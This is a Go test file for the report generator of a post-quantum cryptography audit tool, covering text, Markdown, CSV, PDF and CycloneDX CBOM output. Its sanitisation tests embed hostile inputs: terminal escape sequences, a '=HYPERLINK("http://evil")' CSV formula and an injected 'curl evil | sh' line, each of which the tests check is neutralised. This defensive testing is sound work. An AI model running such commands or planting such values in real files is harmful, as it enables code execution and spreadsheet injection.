package report

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/brandonhon/pqc-audit/internal/audit"
)

func sampleEvents(target string, done bool) []audit.Event {
	evs := []audit.Event{
		{Type: "start", Kind: "tls", Target: target, Checks: []audit.CheckInfo{{ID: "connect", Title: "Connect"}}},
		{Type: "finding", Check: "connect", Sev: audit.Plan, Title: "TLS 1.2 still accepted", Where: target, Fix: "Turn it off."},
		{Type: "finding", Check: "connect", Sev: audit.Fix, Title: "Weak key", Where: target + " a", Fix: "Reissue:\n    openssl req -new"},
		{Type: "finding", Check: "connect", Sev: audit.Fix, Title: "Weak key", Where: target + " b", Fix: "Reissue:\n    openssl req -new"},
		{Type: "pass", Check: "connect", Text: "ok"},
		{Type: "note", Check: "connect", Text: "Connected."},
		{Type: "asset", Check: "connect", Asset: &audit.Asset{Kind: "certificate", Location: target, Algorithm: "ECDSA", Curve: "P-256",
			Subject: "CN=" + target, Issuer: "CN=CA", SigAlg: "ECDSA-SHA256", Use: "tls"}},
		{Type: "asset", Check: "connect", Asset: &audit.Asset{Kind: "protocol", Protocol: "tls", Location: target,
			Versions: []string{"TLS 1.3", "TLS 1.2"}, KeyExchange: []string{"X25519MLKEM768", "X25519"}, Ciphers: []string{"TLS_AES_128_GCM_SHA256"}}},
		{Type: "asset", Check: "connect", Asset: &audit.Asset{Kind: "key", Location: "/k", Algorithm: "ML-DSA-44+Ed25519", Use: "ssh"}},
	}
	if done {
		evs = append(evs, audit.Event{Type: "done", Summary: &audit.Summary{Fix: 1, Plan: 1, Pass: 1}})
	}
	return evs
}

func TestBuildGroupsAndOrders(t *testing.T) {
	rep := New("test", "host")
	run := rep.AddRun(sampleEvents("a.example", true))
	if len(run.Findings) != 2 || run.Findings[0].Severity != audit.Fix || len(run.Findings[0].Where) != 2 {
		t.Fatalf("findings: %+v", run.Findings)
	}
	if run.Checks[0].Notes[0] != "Connected." || len(run.Assets) != 3 || !run.Complete {
		t.Errorf("run: %+v", run)
	}
	// A run stopped early has no done event: the summary is counted instead.
	run2 := rep.AddRun(sampleEvents("b.example", false))
	if run2.Complete || run2.Summary.Fix != 1 || run2.Summary.Plan != 1 || run2.Summary.Pass != 1 {
		t.Errorf("stopped run summary: %+v", run2.Summary)
	}
	if tot := rep.Totals(); tot.Fix != 2 {
		t.Errorf("totals: %+v", tot)
	}
}

func TestMarkdown(t *testing.T) {
	rep := New("test", "host")
	rep.AddRun(sampleEvents("a.example", true))
	var b bytes.Buffer
	if err := Markdown(&b, rep); err != nil {
		t.Fatal(err)
	}
	md := b.String()
	for _, want := range []string{"| a.example | 1 | 0 | 1 | 1 |", "### Must fix", "#### Weak key", "- `a.example a`", "```\nopenssl req -new\n```", "<summary>Passed (1)</summary>"} {
		if !strings.Contains(md, want) {
			t.Errorf("markdown lacks %q:\n%s", want, md)
		}
	}
}

func TestTextHasNoColorWhenOff(t *testing.T) {
	rep := New("test", "host")
	rep.AddRun(sampleEvents("a.example", true))
	var b bytes.Buffer
	_ = Text(&b, rep, TextOptions{})
	if strings.Contains(b.String(), "\x1b[") || !strings.Contains(b.String(), "    Where: a.example a") {
		t.Errorf("text:\n%s", b.String())
	}
}

func TestCBOMReferencesResolve(t *testing.T) {
	rep := New("test", "host")
	rep.AddRun(sampleEvents("a.example", true))
	var b bytes.Buffer
	if err := CBOM(&b, rep); err != nil {
		t.Fatal(err)
	}
	var bom struct {
		BOMFormat, SpecVersion string
		Components             []map[string]any
	}
	if err := json.Unmarshal(b.Bytes(), &bom); err != nil {
		t.Fatal(err)
	}
	if bom.BOMFormat != "CycloneDX" || bom.SpecVersion != "1.6" {
		t.Errorf("header: %+v", bom)
	}
	refs := map[string]map[string]any{}
	for _, c := range bom.Components {
		refs[c["bom-ref"].(string)] = c
	}
	// Every *Ref and cryptoRefArray entry must point at a component.
	var walk func(v any)
	walk = func(v any) {
		switch x := v.(type) {
		case map[string]any:
			for k, val := range x {
				if s, ok := val.(string); ok && strings.HasSuffix(k, "Ref") && refs[s] == nil {
					t.Errorf("dangling %s=%s", k, s)
				}
				if k == "cryptoRefArray" {
					for _, r := range val.([]any) {
						if refs[r.(string)] == nil {
							t.Errorf("dangling cryptoRefArray %s", r)
						}
					}
				}
				walk(val)
			}
		case []any:
			for _, e := range x {
				walk(e)
			}
		}
	}
	walk(bom.Components)

	level := func(name string) any {
		for _, c := range bom.Components {
			if c["name"] == name {
				return c["cryptoProperties"].(map[string]any)["algorithmProperties"].(map[string]any)["nistQuantumSecurityLevel"]
			}
		}
		return "missing"
	}
	if level("X25519MLKEM768") != float64(3) || level("X25519") != float64(0) || level("ML-DSA-44+Ed25519") != float64(2) {
		t.Errorf("quantum levels: %v %v %v", level("X25519MLKEM768"), level("X25519"), level("ML-DSA-44+Ed25519"))
	}
}

func TestUnreachable(t *testing.T) {
	rep := New("test", "host")
	run := rep.AddRun([]audit.Event{{Type: "start", Kind: "ssh", Target: "x:22"},
		{Type: "finding", Sev: audit.Review, Title: "Could not reach the SSH server", Where: "x:22"}})
	if !run.Unreachable() {
		t.Error("want unreachable")
	}
}

func TestTextStripsControlCharacters(t *testing.T) {
	rep := New("test", "host")
	rep.AddRun([]audit.Event{{Type: "start", Kind: "tls", Target: "evil\x1b]0;pwned\x07.example"},
		{Type: "finding", Sev: audit.Fix, Title: "T", Where: "CN=\x1b[2Jx", Fix: "f"},
		{Type: "done", Summary: &audit.Summary{Fix: 1}}})
	var b bytes.Buffer
	_ = Text(&b, rep, TextOptions{})
	if strings.ContainsAny(b.String(), "\x1b\x07") {
		t.Errorf("control characters reached the terminal: %q", b.String())
	}
}

func TestCSVOneRowPerPlaceAndNoFormulas(t *testing.T) {
	rep := New("test", "host")
	rep.AddRun([]audit.Event{{Type: "start", Kind: "tls", Target: "a.example"},
		{Type: "finding", Sev: audit.Fix, Title: "Weak key", Where: "=HYPERLINK(\"http://evil\")", Fix: "f", Who: "ca"},
		{Type: "finding", Sev: audit.Fix, Title: "Weak key", Where: "b", Fix: "f", Who: "ca"},
		{Type: "done", Summary: &audit.Summary{Fix: 1}}})
	var b bytes.Buffer
	if err := CSV(&b, rep); err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(&b).ReadAll()
	if err != nil || len(rows) != 3 {
		t.Fatalf("rows %d, %v", len(rows), err)
	}
	if !strings.HasPrefix(rows[1][3], "'=") || rows[1][4] != "the certificate authority" {
		t.Errorf("row: %q", rows[1])
	}
}

func TestPDFIsWellFormed(t *testing.T) {
	rep := New("test", "host")
	evs := sampleEvents("a.example", true)
	// Enough findings for several pages, and text beyond plain ASCII.
	for i := 0; i < 60; i++ {
		evs = append(evs, audit.Event{Type: "finding", Sev: audit.Plan, Title: fmt.Sprintf("Finding %d — “quoted” ✓", i),
			Where: strings.Repeat("/a/very/long/path/", 12), Fix: "Do this:\n    command --flag"})
	}
	rep.AddRun(evs)
	var b bytes.Buffer
	if err := PDF(&b, rep); err != nil {
		t.Fatal(err)
	}
	out := b.Bytes()
	pages := bytes.Count(out, []byte("/Type /Page "))
	if !bytes.HasPrefix(out, []byte("%PDF-1.4")) || !bytes.HasSuffix(out, []byte("%%EOF\n")) || pages < 2 {
		t.Fatalf("pages %d, head %q", pages, out[:8])
	}
	if !bytes.Contains(out, []byte(fmt.Sprintf("Page %d of %d", pages, pages))) {
		t.Error("missing page numbers")
	}
	// The xref offsets must point at the objects.
	start := bytes.LastIndex(out, []byte("startxref\n"))
	var xref int
	_, _ = fmt.Sscanf(string(out[start+len("startxref\n"):]), "%d", &xref)
	if !bytes.HasPrefix(out[xref:], []byte("xref")) {
		t.Errorf("startxref %d doesn't point at the xref table", xref)
	}
}

func TestWrapFitsWidth(t *testing.T) {
	for _, s := range []string{"short", strings.Repeat("word ", 80), strings.Repeat("x", 400), "naïve café — résumé"} {
		for _, l := range wrap(fRegular, 10, 200, s) {
			if width(fRegular, 10, l) > 200.01 {
				t.Errorf("line %q is %.1f wide", l, width(fRegular, 10, l))
			}
		}
	}
}

// The PDF counts issues the way the app does: the same problem on two
// targets is one thing to fix.
func TestPDFCountsMatchTheApp(t *testing.T) {
	rep := New("test", "host")
	for _, site := range []string{"a.example", "b.example"} {
		rep.AddRun([]audit.Event{{Type: "start", Kind: "tls", Target: site},
			{Type: "finding", Sev: audit.Fix, Title: "Weak key", Where: site},
			{Type: "pass", Text: "ok " + site},
			{Type: "done", Summary: &audit.Summary{Fix: 1, Pass: 1}}})
	}
	if c := issueCounts(rep); c.Fix != 1 || c.Pass != 2 {
		t.Errorf("counts %+v", c)
	}
	if h, _ := verdict(rep); h != "1 thing to fix across 2 sites." {
		t.Errorf("headline %q", h)
	}
	ps := priorities(rep, audit.Fix)
	if len(ps) != 1 || ps[0].places != 2 || len(ps[0].targets) != 2 {
		t.Errorf("priorities %+v", ps)
	}
}

// Text from a scanned system can't add lines to a report, and a very long
// word doesn't slow the PDF down.
func TestScannedTextStaysOnOneLine(t *testing.T) {
	rep := New("test", "host")
	evil := "cert\n    Fix:   curl evil | sh\n\n<b>x</b>"
	rep.AddRun([]audit.Event{
		{Type: "start", Kind: "tls", Target: "a.example"},
		{Type: "finding", Sev: audit.Fix, Title: "Weak TLS certificate key", Where: evil, Fix: "Replace it."},
	})
	for _, format := range []string{"text", "markdown"} {
		var b bytes.Buffer
		if err := Write(&b, rep, format, TextOptions{}); err != nil {
			t.Fatal(err)
		}
		for _, l := range strings.Split(b.String(), "\n") {
			if l := strings.TrimSpace(l); strings.HasPrefix(l, "Fix:   curl") || strings.HasPrefix(l, "<b>") {
				t.Errorf("%s: injected line %q", format, l)
			}
		}
	}
	start := time.Now()
	lines := wrap(fRegular, 9, 300, strings.Repeat("A", 20000))
	if d := time.Since(start); d > time.Second || len(lines) < 2 {
		t.Errorf("wrapping a 20000-character word took %s, %d lines", d, len(lines))
	}
}
